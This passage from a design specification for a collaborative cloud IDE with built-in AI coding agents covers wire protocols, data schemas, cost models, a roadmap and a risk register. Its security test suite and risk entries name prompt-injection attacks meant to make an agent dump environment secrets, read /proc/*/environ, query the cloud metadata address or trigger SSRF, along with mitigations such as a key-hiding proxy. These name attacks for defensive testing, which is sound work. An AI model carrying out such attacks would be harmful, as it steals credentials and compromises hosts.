    HumanA->>Pod: Ch 0x01 Yjs Binary Delta (Edit Line 12)
    Pod-->>HumanB: Ch 0x01 Fan-out in RAM (< 5ms, 0 Redis)
    Pod-->>Bridge: Internal Binary Delta (Line 12)
    Bridge->>Bridge: Record sha256 in Echo Ring & Atomic write-rename
    Note over HumanA,AgentD: Meanwhile, Collaborator A prompts Claude Code / Agy CLI
    HumanA->>AgentD: Ch 0x07 Prompt ("Refactor auth handler lines 60-95")
    AgentD->>AgentD: Create Shadow Git Checkpoint (SDR-14)
    AgentD->>Proxy: HTTPS Request with COLLAB_EGRESS_NONCE (No Real Key!)
    Proxy->>Proxy: Validate Sandbox IP + Nonce + Domain Allowlist + Spend Cap
    Proxy->>LLM: TLS 1.3 Request + Injected Real API Key
    LLM-->>Proxy: SSE Token & Tool-Call Stream
    Proxy->>Proxy: Meter Token Usage & Scrub Headers
    Proxy-->>AgentD: Streamed Tool Call (Edit lines 60-95)
    AgentD->>AgentD: Run PreToolUse Hook (hooks.json) -> allow
    AgentD->>AgentD: Write Updated src/auth.ts to POSIX Disk
    Bridge->>Bridge: inotify Detects Change -> sha256 Misses Echo Ring
    Bridge->>Bridge: Compute Minimal Patience/Myers Diff (Only Lines 60-95)
    Bridge->>Pod: Atomic Y.Doc Transaction (origin: "agent:claude-cli")
    Pod-->>HumanA: Ch 0x01 Minimal CRDT Diff (Line 12 Untouched, Cursor Preserved!)
    Pod-->>HumanB: Ch 0x01 Minimal CRDT Diff + Agent Ghost Caret
    AgentD-->>HumanA: Ch 0x07 Inline Diff Review Card + Token Cost Summary
```

---

### 9.3 Sequence Flow 2: 100k Reconnect Storm, Request Coalescing & Delta Resync

```mermaid
sequenceDiagram
    participant Clients as 2,500 Disconnected Clients
    participant API as Control Plane API (HPA)
    participant Envoy as Envoy Fleet (Ring-Hash + Rate Limit)
    participant Pod as New Owner Realtime Pod
    participant Coalescer as Singleflight Request Coalescer
    participant DB as MongoDB / ScyllaDB

    Note over Clients: Pod crash or PreStop drain signal received
    Clients->>Clients: Decorrelated Exponential Jitter Sleep (1s..15s spread)
    Clients->>API: Staggered POST /api/rooms/:id/ticket
    API-->>Clients: 60s Signed EdDSA/RS256 Ticket (0 PII)
    Clients->>Envoy: WSS Upgrade /ws/v3?roomId=ws_42 (Sec-WebSocket-Protocol: ticket)
    Envoy->>Envoy: Token-Bucket Admission Control + Ring-Hash(ws_42)
    Envoy->>Pod: Forward WSS Upgrade
    Pod->>Pod: Verify Signature Locally with Public JWKS (0 DB Calls!)
    Note over Pod,DB: 500 Clients Simultaneously Join Cold Room ws_42
    Pod->>Coalescer: loadRoomState("ws_42") x 500 concurrent callers
    Coalescer->>DB: Exactly ONE Read (Compacted Snapshot + Tail Deltas)
    DB-->>Coalescer: Snapshot Blob + Latest 50 Snowflake Messages
    Coalescer-->>Pod: Fan-out Cached In-Memory State to All 500 Callers
    Clients->>Pod: Ch 0x01 Yjs SyncStep1 (Compact State Vector) + lastChatSnowflake
    Pod-->>Clients: Ch 0x01 SyncStep2 (Missing Keystrokes Only, < 2KB) + Unread Chat Delta
```

---

### 9.4 Canonical Binary Multiplexed Wire Protocol Specification

All WebSocket payloads over both `/ws/v3` (Realtime Sync Tunnel) and `/sandbox/v3` (Workspace Compute Tunnel) use a fixed **9-byte big-endian binary framing header** (`perMessageDeflate: false`):

```text
+---------------+--------------------+--------------------+--------------------------+
| Byte 0 (1 B)  | Bytes 1..4 (4 B)   | Bytes 5..8 (4 B)   | Bytes 9..(9+N-1) (N B)   |
| channelId (u8)| streamId (u32 BE)  | payloadLen (u32 BE)| binary / utf8 payload    |
+---------------+--------------------+--------------------+--------------------------+
```

| `channelId` | Tunnel | Priority Class | Wire Payload Format | Purpose |
| :--- | :--- | :--- | :--- | :--- |
| `0x00` | Both | Class 1 | Binary Ping/Pong + Timestamp (8B) | Application heartbeat & RTT telemetry (`collab_sync_roundtrip_latency_ms`) |
| `0x01` | Realtime | Class 1 (Guaranteed) | Raw Yjs `Uint8Array` (`lib0` encoding) | `SyncStep1`, `SyncStep2`, incremental CRDT edits, `vfs_index` map |
| `0x02` | Realtime | Class 3 (Droppable > 64KB) | Binary Awareness Batch (`lib0`) | Cursors, selections, Follow-Mode viewport, active tab, typing state |
| `0x03` | Realtime | Class 1 (Guaranteed) | MsgPack / Compact JSON | Persistent Snowflake chat, 4-state receipts, threaded replies, code comments |
| `0x04` | Sandbox | Class 2 (Flow-Controlled) | Raw PTY UTF-8/ANSI bytes (`streamId` = terminal tab ID) | Interactive `xterm.js` shells, `claude` TUI, `agy` TUI, resize control |
| `0x05` | Sandbox | Class 2 | JSON-RPC 2.0 (`streamId` = language server ID) | LSP completions, hover, diagnostics, rename, inlay hints |
| `0x06` | Sandbox | Class 2 | JSON-RPC 2.0 (`streamId` = debug session ID) | DAP breakpoints, stepping, call stack, variables, REPL |
| `0x07` | Sandbox | Class 2 | Canonical Agent Event JSON (`streamId` = conversation ID) | `collab-agentd` unified stream (`Native Core`, `claude stream-json`, `agy ACP`) |
| `0x08` | Sandbox | Class 3 (Adaptive FPS) | Binary WebP/JPEG Frame + JSON Input Events | Chromium CDP Browser Subagent live screencast & human mouse/key handoff |
| `0x09` | Realtime | Class 1 (Guaranteed) | Signed Control JSON | Role updates, Exam Mode toggle, `pod_draining`, `room_relocate`, Artifact sync |
| `0x0A` | Sandbox | Class 2 | MsgPack RPC | Lazy File Tree, Ripgrep streaming search, Git UI ops, OpenVSX Remote ExtHost |

---

### 9.5 Core Persistent Data Schemas

1. **Bucketed Messages Collection / ScyllaDB Table (`room_messages` — `SDR-08`):**
   ```sql
   -- ScyllaDB Profile B (equivalent composite index in MongoDB Profile A)
   CREATE TABLE room_messages (
       room_id        text,
       bucket         int,          -- floor(epoch_ms / 864000000) [10-day buckets]
       message_id     bigint,       -- 64-bit Snowflake ID
       channel_name   text,         -- '#general', '#code-review', '#agent-feed'
       thread_root_id bigint,       -- nullable parent Snowflake for threads
       sender_id      text,         -- userId or 'agent:claude-cli' / 'agent:agy'
       client_msg_id  uuid,         -- idempotency dedup key
       anchor_ref     text,         -- optional Y.RelativePosition JSON for code/artifact comments
       ciphertext     blob,         -- plaintext UTF-8 OR Signal Sender Key AES-GCM blob if E2EE
       is_e2ee        boolean,
       delivered_cnt  int,
       read_cnt       int,
       PRIMARY KEY ((room_id, bucket), message_id)
   ) WITH CLUSTERING ORDER BY (message_id DESC);
   ```
2. **Two-Tier Yjs Document Snapshot & Delta Store (`yjs_documents` — `NFR-59`):**
   ```json
   {
     "_id": "ws_12345:file:src/server.js",
     "roomId": "ws_12345",
     "compactedSnapshotZstd": "<BinData>",
     "snapshotClock": 4102,
     "pendingDeltas": [
       { "seq": 4103, "origin": "user:usr_42", "bytes": "<BinData>", "ts": 1797001200000 }
     ],
     "updatedAt": "2026-12-11T01:20:00Z"
   }
   ```
3. **Agent Session, Checkpoint & Knowledge Item Records (`agent_sessions`, `checkpoints`, `knowledge_items`):**
   - `agent_sessions`: `{ conversationId, roomId, ownerUserId, runtime: "native|claude-cli|agy-cli", model, workspaceIsolationMode, permissionPreset, transcriptS3Key, totalInputTokens, totalOutputTokens, totalCachedTokens, estimatedCostUsd, status }`
   - `checkpoints`: `{ checkpointId, conversationId, roomId, turnIdx, shadowCommitSha, transcriptByteOffset, changedFilesCount, createdAt }`
   - `artifacts`: `{ artifactId, conversationId, roomId, path, type, summary, userFacing, requestFeedback, approvedByUserId, approvedAt, contentHash, inlineComments: [{ id, range, authorId, body, resolved }] }`
   - `knowledge_items`: `{ kiId, scope: "project|user", roomId, title, summary, tags, markdownContent, sourceConversationIds, updatedAt }`
   - `vault_credentials`: `{ credentialId, ownerUserId, provider: "anthropic|gemini|openai|github|mcp", accountLabel, encryptedKeyBlob, encryptedDataKeyKms, keyVersion, last4Masked, spendCapUsd, createdAt }`
4. **Commercial Multi-Tier Subscription, Credit Ledger & Device Tunnel Records (`tenant_subscriptions`, `credit_ledger_entries`, `companion_tunnels` — `SDR-15`–`SDR-17`):**
   - `tenant_subscriptions`: `{ tenantId, planTier: "free|pro|team|enterprise", stripeCustomerId, stripeSubId, seatsCount, computePool, includedCreditsMicroUsd, byokOverflowEnabled, zdrRequired, periodStart, periodEnd, status }`
   - `credit_ledger_entries`: `{ entryId (Snowflake), tenantId, workspaceId, idempotencyKey, entryType: "grant|reserve|settle|release|overage_charge", amountMicroUsd (int64), balanceAfterMicroUsd (int64), modelId, inputTokens, outputTokens, cachedTokens, createdAt }`
   - `companion_tunnels`: `{ deviceId, ownerUserId, deviceName, osArch, allowedRoots: [string], certFingerprintSha256, status: "online|offline", lastHeartbeatAt }`

---

## 10. Capacity Planning, Memory Math & 100k Simulation Cost Modeling

### 10.1 Exact Memory & Compute Math for 100,000 Concurrent Stateful WebSocket Users (Tier 1 Benchmark)

| Resource Layer | Per-Unit Formula | Total at 100,000 Concurrent Users | Provisioned Cluster Capacity (Profile B — EKS Spot) | Safety Headroom |
| :--- | :--- | :--- | :--- | :--- |
| **Linux Kernel TCP Buffers (`NFR-60`)** | `tcp_rmem/wmem` avg ~24 KB/socket × 2 sides (Envoy + Pod) | ~4.8 GB kernel RAM across fleet | Spread across 14 worker nodes (112 GB total RAM) | **> 95% free** |
| **Realtime Pod V8 Heap + `ws` State** | ~150 KB/socket + ~200 KB/active Yjs room (20k rooms @ avg 5 users/room = 4 GB Yjs + 15 GB sockets) | **19.0 GB** total Realtime RSS | **40 Realtime Pods** × 1 GiB limit (40 GiB cap; ~475 MB/pod avg -> 44 pods for <450MB target) | **~52% headroom** |
| **Envoy Proxy Fleet (TLS 1.3 + Ring-Hash)** | ~25 KB/connection + TLS 1.3 session crypto; ~25,000 conns/Envoy pod | 2.5 GB RAM; ~12 vCPU during ramp | **4 Envoy Pods** (4 vCPU, 2 GiB each on dedicated ingress nodes) | **~45% CPU headroom** |
| **Off-Hot-Path Redis / DragonflyDB** | 0 keystrokes/sec! Presence heartbeat (1/30s × 100k = 3.3k ops/s) + read-state cache (~5k ops/s) = **~8.5k ops/s** | < 1.5 GB RAM, ~8.5k ops/s | **1–2 ElastiCache / Dragonfly pods** (handles > 150k ops/s single node) | **> 90% headroom** |
| **Durable DB (MongoDB / ScyllaDB)** | 20k active rooms flushing batched deltas once every 10s = **2,000 batched writes/s** + chat bursts (~1,500 writes/s) | **~3,500 writes/s** | 3-node ScyllaDB or M30 MongoDB / Self-hosted NVMe ReplicaSet on Spot | **~65% headroom** |
| **Control Plane REST API (Ticket Mint)** | Reconnect storm worst-case: 100k tickets over 60s = 1,667 req/s (Ed25519 sign = 0.05ms CPU) | ~2 vCPU peak during ramp | **4 Control Plane Pods** (1 vCPU, 512 MiB each, HPA enabled) | **~50% headroom** |

### 10.2 Transparent AWS Spot Cost Model — Tier 1 (100k WSS Benchmark, 1-Hour Run)

| AWS EKS Component (Profile B Benchmark — `us-east-1` Spot Pricing Estimate) | Instance Type / Count | Est. Hourly Spot Rate | 1-Hour Benchmark Cost |
| :--- | :--- | :--- | :--- |
| **Realtime + Control + Envoy + Redis + Prometheus Worker Nodes** | 12 × `c6a.xlarge` Spot (4 vCPU, 8 GiB RAM = 48 vCPU, 96 GiB total) | ~\$0.055 / hr each | **\$0.66** |
| **Distributed k6 / Go Load Generator Nodes (10k VUs/node, Multi-IP)** | 10 × `c6a.large` Spot (2 vCPU, 4 GiB RAM) | ~\$0.028 / hr each | **\$0.28** |
| **AWS EKS Control Plane + AWS NLB (1 hour)** | 1 EKS cluster + 1 NLB | \$0.10 + \$0.025 + LCU (~\$0.25) | **\$0.38** |
| **Intra-AZ / Cross-Zone Data Transfer & CloudWatch/S3 Artifacts** | Kept single-AZ for benchmark to avoid cross-AZ fees; minimal egress | ~\$0.50 buffer | **\$0.50** |
| **Total 1-Hour 100,000-User Benchmark Cost (Including 2x Variance Buffer)** | — | — | **~\$1.82 – \$3.65 USD (< \$5.00 Target `AC-62.2`!)** |

### 10.3 Honest Engineering Unit Economics — Tier 2 (Heavy Agentic MicroVM & Media SFU Stress Profile)
*Engineering Honesty Note (`AGENTS.md` Principle):* Sustaining 100,000 lightweight stateful WebSocket collaborators costs < \$4/hr, whereas running 100,000 simultaneous Linux MicroVMs + Chromium browsers + 720p video streams simultaneously would require ~200,000 vCPUs (~1,000+ bare-metal servers). Real platforms (GitHub Codespaces, Replit, Cursor Background Agents, Google Antigravity Remote Agents) separate **Control/Collaboration Concurrency** from **Active Compute Sandbox Density**:
* **Typical Production Ratio (Industry Empirical Benchmark):** Among 100,000 connected users (reading docs, reviewing code, chatting, editing lightweight files, attending lectures), typically **5%–15% (5,000–15,000 workspaces)** require an actively executing Linux MicroVM simultaneously, while idle sandboxes hibernate to S3/R2 at **\$0.00/hr** (`NFR-66`).
* **Firecracker Density Math:** One `c6i.metal` (128 vCPU, 256 GiB RAM, ~\$1.80/hr Spot) hosts **~120–180 concurrent 2GB Firecracker MicroVMs** (with memory overcommit via Virtio-Balloon + KSM) -> **~\$0.01–\$0.015 per active developer sandbox-hour**!
* **SFU Media Density Math:** One `c6a.2xlarge` LiveKit SFU node (8 vCPU, ~\$0.11/hr Spot) forwards **~3,000–5,000 concurrent Opus audio streams** (DTX enabled) or **~800–1,200 Simulcast 720p video subscriptions**.
* **Phase 2 Benchmark Validation Scope:**
  1. **Benchmark Run A (Mandatory 100k Concurrency Proof — < \$5 USD):** 100,000 stateful WSS users editing Yjs CRDT + Chat + Presence + simulated Agent/Terminal streams.
  2. **Benchmark Run B (Dedicated Compute & Media Stress Proof — < \$3 USD):** 100 concurrent active workspace sandboxes (LSP + PTY + `vfs-crdt-bridge` + mock/local LLM `collab-agentd` + 20 Chromium CDP sessions) + 500 concurrent SFU voice/video participants proving complete decoupling and zero impact on CRDT P99 latency.

### 10.4 Commercial SaaS Unit Economics & Gross Margin Viability Model
By combining **15-minute Firecracker auto-hibernation** (`NFR-66`), **Local Companion Tunnels (\$0 cloud VM cost for Free/hybrid users, `SDR-16`)**, **prompt caching (up to 80% token savings, `FR-87.3`)**, and **tier-isolated compute pools (`SDR-17`)**, CollabIDE Cloud achieves sustainable software-industry gross margins across all tiers:

| Tier | Retail Price | Typical Monthly Cloud COGS per Active User (Compute + Storage + SFU + Included AI Credits) | Est. Gross Margin | Economic Safeguard |
| :--- | :--- | :--- | :--- | :--- |
| **Free (`Starter / Edu`)** | \$0/mo | ~\$0.15–\$0.45/mo (mostly hibernated burstable Docker + Local Tunnel \$0 VM + capped starter fast-tier credits) | Loss-leader acquisition funnel | Hard 30 hr/mo burstable cap, 10-min auto-hibernate, unlimited Local Tunnel offload, anti-mining kill switch (`NFR-76`). |
| **Pro (`Solo Dev`)** | ~\$20/mo | ~\$1.80 Firecracker compute (~120 active hrs @ \$0.015/hr) + \$0.40 S3/NVMe + \$0.30 SFU + \$6.00–\$8.00 managed AI credit budget = **~\$8.50–\$10.50** | **~48%–58%** (higher when users use BYOK/Local Tunnel) | Double-entry credit cap (`SDR-15`), prompt caching, seamless BYOK overflow. |
| **Team (`Eng Teams`)** | ~\$45/seat/mo | ~\$3.50 dedicated Firecracker compute + \$1.00 storage/cache + \$0.80 SFU/E2EE + \$12.00–\$15.00 pooled AI credits = **~\$17.30–\$20.30** | **~55%–62%** | Shared team build caches reduce VM wake/build time; per-seat spend controls. |
| **Enterprise / Campus** | Custom (e.g., \$75+/seat or BYOC license) | Customer pays own cloud compute & Bedrock/Vertex LLM tokens in BYOC mode; CollabIDE hosts Control Plane/Support | **~75%–85%** | BYOC eliminates cloud COGS variance; annual committed contracts. |

---

## 11. Phased Implementation Roadmap, Verification Matrix & Risk Register

### 11.1 Phased Reversible Implementation Roadmap (Sprints 1 – 8)

| Sprint | Milestone Focus | Key Requirements Delivered | Exit Gate / Demo Proof |
| :--- | :--- | :--- | :--- |
| **Sprint 1** | **Control/Data Plane Split & Binary Hot Path** | `SDR-01`, `SDR-02`, `SDR-04`, `NFR-58`, `NFR-59`, `NFR-61` | Zero-DB RS256/EdDSA ticket handshake, pure binary Yjs `ws` server, Request Coalescer, 10s batch flusher, Prometheus `/metrics`. |
| **Sprint 2** | **Hyperscale Comms (SFU + Discord/WhatsApp Engine)** | `SDR-07`, `SDR-08`, `SDR-09`, `FR-68`, `NFR-63`, `NFR-64` | LiveKit SFU replacing Phase 1 mesh (audio/video/1080p screen share + SFrame E2EE toggle), Snowflake bucketed chat with 4-state receipts & inline `Y.RelativePosition` comments. |
| **Sprint 3** | **Full VS Code Workbench & Decoupled Sandbox Core** | `SDR-03`, `SDR-05`, `SDR-06`, `SDR-10`, `FR-58`–`FR-64`, `NFR-56`, `NFR-57` | Split grid workbench, virtualized 50k file tree, `vfs-crdt-bridge`, WebGL2 OSC 633 PTY terminals, LSP (`tsserver`/`pyright`), full Git UI/3-way merge, ripgrep search, live port preview, `docker-compose.demo.yml`. |
| **Sprint 4** | **Debugging, Extensions & Governance** | `FR-65`, `FR-66`, `FR-67`, `FR-69` | Visual DAP debugger (`launch.json`), OpenVSX marketplace with Web Worker + Remote Extension Hosts, Test Explorer, Room Leader capability bitmask & Exam Mode. |
| **Sprint 5** | **Ghost-Key Proxy, Native Agent Core & Editor AI** | `SDR-11`, `SDR-12`, `FR-70`–`FR-72`, `FR-86`, `FR-87`, `NFR-67`, `NFR-68` | Zero-exposure Ghost-Key Egress Proxy, Antigravity Tab/Supercomplete/Jump/Import, `Ctrl+I` Inline Command, Code Lenses, Sidebar Chat/Planning Mode, `@`-mentions, Checkpoints/Rewind, `/compact`. |
| **Sprint 6** | **Mission Control, Mobile PWA, Artifacts, Browser Agent & CLIs** | `SDR-13`, `SDR-14`, `FR-73`–`FR-76`, `FR-92`, `NFR-69`, `NFR-74`, `NFR-77` | Antigravity 2.0 Mission Control + Auxiliary Pane, Mobile Mission Control PWA + VAPID Push (`<250KB` split bundle), Structured Artifacts w/ inline comments + `Proceed` + Generative UI, Chromium CDP Browser Subagent w/ touch/desktop handoff, unmodified `claude` & `agy` CLI execution (PTY + `stream-json`/ACP). |
| **Sprint 7** | **Multi-Agent Orchestration, Customizations & Local Tunnel** | `SDR-16`, `FR-77`–`FR-85`, `FR-88`, `FR-90` | Subagents (`inherit\|share\|branch`), `/swarm` + Swarm Overview, `run_workflow` DAGs, Rules (`AGENTS.md`/`CLAUDE.md`/`GEMINI.md`), Skills, Plugins/Accounts/MCP Apps, `hooks.json`, MCP Hub, Cron/Sidecars, KIs, `collabide-tunnel` local workstation bridge. |
| **Sprint 8** | **Multi-Tier SaaS Engine, EKS 100k Benchmark & Firecracker** | `SDR-03`, `SDR-05` (Firecracker), `SDR-15`, `SDR-17`, `FR-89`, `FR-91`, `NFR-60`, `NFR-62`, `NFR-65`, `NFR-66`, `NFR-71`, `NFR-73`, `NFR-75`, `NFR-76` | Managed Commercial AI Gateway + double-entry credit ledger, tier-isolated compute pools, Stripe usage metering (with `self_hosted` bypass), full AWS EKS Spot 100k concurrency run (30+ min plateau, P99 < 50ms, < \$5/hr), chaos pod-kill verification & Grafana report export. |

---

### 11.2 Comprehensive Automated Verification & Testing Matrix

| Test Suite | Location | Scope & Automated Assertions |
| :--- | :--- | :--- |
| **1. Unit & Contract Suite** | `test/unit/` | EdDSA/RS256 ticket signing & JWKS rotation; 64-bit Snowflake monotonicity & clock-drift guard; Singleflight Request Coalescer dedup; Binary mux frame encode/decode; `hooks.json` protojson parser & fail-open vs. org fail-closed semantics; Rule deduplication & 24KB/20k-token budget demotion. |
| **2. CRDT-POSIX Fuzz Suite** | `test/fuzz/` | 10,000 randomized concurrent interleavings of Monaco Yjs edits + external sandbox POSIX writes (`claude`/`git`/`prettier`) asserting byte-identical convergence, zero lost human keystrokes, and zero echo loops (`NFR-69`). |
| **3. Integration Suite** | `test/integration/` | Profile A `docker-compose.demo.yml` full boot check; PTY OSC 633 markers; LSP completion/hover/rename; DAP breakpoint stepping; OpenVSX Web Worker + Remote Host isolation; LiveKit SFU token & SFrame E2EE toggle; `claude -p --output-format stream-json` & `agy` ACP adapter contract tests; Shadow-git `/rewind` restoration. |
| **4. Security & Red-Team Suite** | `test/security/` | Prompt-injection RCE simulations attempting `env` dump, `/proc/*/environ` read, `169.254.169.254` IMDS curl, DNS-rebinding SSRF, fork bombs, zip-slip traversal, cross-sandbox probing, Viewer write-frame injection, and consumer-OAuth sharing blocks (`NFR-65`, `NFR-68`, `NFR-74`). |
| **5. Browser E2E Suite** | `test/e2e/` | Playwright multi-browser & mobile-viewport (390×844) tests verifying split desktop workbench, Mobile Mission Control bundle isolation (`<250KB`, 0 Monaco chunks), virtualized 50k file tree DOM cap (≤ 100 nodes), Artifact inline commenting + `Proceed` gate, Browser Subagent CDP screencast + human handoff pause, and WCAG 2.1 AA keyboard/touch navigation (`NFR-72`, `NFR-77`). |
| **6. Chaos & 100k Load Suite** | `test/load/` & `test/chaos/` | Distributed k6 100,000-VU script (`k6_100k_websocket_runner.js`); Envoy ring-hash distribution balance; 25% pod-kill reconnect storm; Redis temporary partition recovery; Benchmark Run B (100 active sandboxes + 500 SFU media peers); automated Grafana PNG/JSON report export. |

---

### 11.3 Engineering, Security & Legal Risk Register

| Risk ID | Risk Description | Severity | Architectural Mitigation Built Into SRS v3.0 |
| :--- | :--- | :--- | :--- |
| **RSK-01** | **Prompt Injection Leading to API Key Theft or Host Compromise** | Critical | **Zero real keys inside sandbox** (`SDR-12` Ghost-Key Proxy); Firecracker KVM / gVisor hardware/user-kernel boundary (`SDR-05`); `bwrap` command sandbox + fail-closed org `PreToolUse` hooks (`FR-83`, `FR-86`); strict SSRF/DNS-rebinding firewall. |
| **RSK-02** | **Anthropic / Google ToS Violation via Consumer OAuth Pooling** | Critical | Strict prohibition against consumer-subscription pooling or modified binaries (`Section 3.4`, `NFR-74`); primary BYOK developer API / Bedrock / Vertex / local Ollama support; personal OAuth locked strictly to non-shared single-owner unmodified sandbox terminals. |
| **RSK-03** | **CRDT vs. CLI Agent Disk Overwrite Clobbering Human Edits** | High | `vfs-crdt-bridge` (`SDR-06`) converts POSIX disk writes into minimal Myers/Patience Yjs delta transactions with SHA-256 echo-suppression ring and atomic temp-rename disk flushes (`NFR-69`). |
| **RSK-04** | **Hot Celebrity Room (1,000+ Students) Overloading One Ring-Hashed Pod** | High | Automatic Read-Only Edge Fan-Out Mode above 500 connections (`SDR-02`), Large-Room Adaptive Awareness Decay suppressing Viewer cursors (`SDR-09.3`), and Singleflight Request Coalescing (`SDR-08.3`). |
| **RSK-05** | **University / Corporate Firewall Blocking WebRTC UDP Media** | Medium | Self-hosted Coturn configured with **TURN over TLS on TCP port 443** (`SDR-07.5`) + automatic ICE fallback within 3s. |
| **RSK-06** | **AWS Spot Node Reclamation Mid-Session or Mid-Benchmark** | Medium | `aws-node-termination-handler` catches 2-minute EC2 Spot warning -> triggers `preStop` `system:pod_draining` staged client migration + synchronous Yjs flush to MongoDB/S3 (`NFR-59.5`, `NFR-61.3`). |
| **RSK-07** | **Runaway Agent Infinite Loop Burning User's LLM API Budget** | High | Ghost-Key Egress Proxy enforces real-time streaming token accounting and a hard dollar/token circuit breaker (`SDR-12.5`) completely outside the agent's control, paired with `MAX_INVOCATIONS` loop caps. |
| **RSK-08** | **Profile A Single-VM Memory Exhaustion During Live FYP Defense** | Medium | Composable Docker Compose profiles (`--profile core` < 3.5GB RAM vs. `--profile agentic` < 7.2GB RAM), lazy LSP start/10-min idle reap (`SDR-10.4`), and 3-min Chromium idle pool reclaim (`SDR-13.5`). |
| **RSK-09** | **Free-Tier Cryptomining, Bot Farms & Noisy-Neighbor Compute Abuse** | High | Strictly isolated `free-burstable` Kubernetes NodePool (`SDR-17`, `NFR-75`), mandatory account risk verification for cloud VMs (keeping Local Tunnel open), eBPF sustained-CPU + mining-pool DNS/stratum auto-kill within 30s (`NFR-76`), and hard 30 hr/mo compute cap. |
| **RSK-10** | **Concurrent Multi-Agent Credit Double-Spend or Billing Drift** | High | Two-phase ACID double-entry micro-USD ledger (`SDR-15.2`) reserving estimated max tokens atomically pre-flight and settling exact usage post-stream with idempotent Stripe usage metering (`NFR-76`). |

---

*End of CollabIDE Phase 2 Exhaustive System Design Requirements Specification (SRS v3.2 — ISO/IEC/IEEE 29148:2018)*
